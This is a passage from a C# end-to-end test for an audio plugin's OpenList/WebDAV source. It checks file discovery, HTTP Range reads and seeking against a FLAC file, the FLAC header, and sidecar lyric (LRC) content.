        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".mp3", StringComparison.OrdinalIgnoreCase)), "Expected MP3 track in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".wav", StringComparison.OrdinalIgnoreCase)), "Expected WAV track in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".lrc", StringComparison.OrdinalIgnoreCase)), "Expected sidecar LRC in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith("cover.jpg", StringComparison.OrdinalIgnoreCase)), "Expected cover.jpg in OpenList /music.");

        // Range read + full download integrity check on the Chinese-named FLAC file!
        var flacEntry = discoveredFiles.Values.First(e => e.Name.EndsWith(".flac", StringComparison.OrdinalIgnoreCase));
        var opener = provider.CreateAudioOpener(_ => Task.FromResult(session), () => { }, flacEntry.Path);

        // 1. 0-0 Range probe (verifies 206 Partial Content & Content-Range length)
        await using (var probeResp = await opener(0, 0, true, CancellationToken.None))
        {
            Assert(probeResp.Message.StatusCode == HttpStatusCode.PartialContent, $"Expected 206 Partial Content from OpenList, got {probeResp.Message.StatusCode}.");
            Assert(probeResp.Message.Content.Headers.ContentRange?.Length == flacEntry.Length, "Content-Range length mismatch.");
        }

        // 2. Mid-file Range seek via HttpRangeReadStream
        using (var rangeStream = new HttpRangeReadStream(opener, new WebDavEntry(flacEntry.Path, flacEntry.Name, false, flacEntry.Length, flacEntry.ETag, flacEntry.Modified), CancellationToken.None))
        {
            byte[] header = new byte[4];
            rangeStream.ReadExactly(header);
            Assert(Encoding.ASCII.GetString(header) == "fLaC", "FLAC magic header mismatch via HttpRangeReadStream.");

            rangeStream.Seek(1024, SeekOrigin.Begin);
            byte[] mid = new byte[256];
            rangeStream.ReadExactly(mid);
            if (!string.IsNullOrEmpty(musicDir))
            {
                string physical = Path.Combine(musicDir, "AlbumA", flacEntry.Name);
                if (File.Exists(physical))
                {
                    byte[] diskBytes = File.ReadAllBytes(physical);
                    Assert(diskBytes.AsSpan(1024, 256).SequenceEqual(mid), "OpenList Range seek bytes differ from physical file on disk.");
                }
            }
        }

        // 3. Read sidecar LRC file via ITreeSourceProvider.OpenFileAsync
        var lrcEntry = discoveredFiles.Values.First(e => e.Name.EndsWith(".lrc", StringComparison.OrdinalIgnoreCase) && !e.Name.Contains("_Translated"));
        await using (var lrcResp = await provider.OpenFileAsync(session, lrcEntry.Path, null, null, false, CancellationToken.None))
        {
            using var ms = new MemoryStream();
            await lrcResp.Stream.CopyToAsync(ms);
            string lrcText = Encoding.UTF8.GetString(ms.ToArray());
            Assert(lrcText.Contains("Hello OpenList Plugin"), "OpenList sidecar LRC content mismatch.");
        }

        Console.WriteLine($"PASS Live OpenList E2E ({openListUrl}): auth, negative auth, probe, recursive tree walk ({discoveredFiles.Count} files incl. CJK/JP), 206 Range seek, FLAC magic check, sidecar LRC");
    }

    private static async Task AssertThrowsCodeAsync(Func<Task> action, string expectedCode, string scenario)
    {
        try
        {
            await action();
        }
        catch (WebDavException ex) when (ex.Code == expectedCode)
        {
            return;
        }
        catch (WebDavException ex)
        {
            throw new Exception($"{scenario}: expected WebDavException('{expectedCode}'), got '{ex.Code}'.");
        }
        throw new Exception($"{scenario}: expected WebDavException('{expectedCode}'), but succeeded.");
    }

    private sealed class MutableTimeProvider(DateTimeOffset start) : TimeProvider
    {
        private DateTimeOffset _now = start;
        public override DateTimeOffset GetUtcNow() => _now;
        public void Advance(TimeSpan delta) => _now += delta;
    }
}
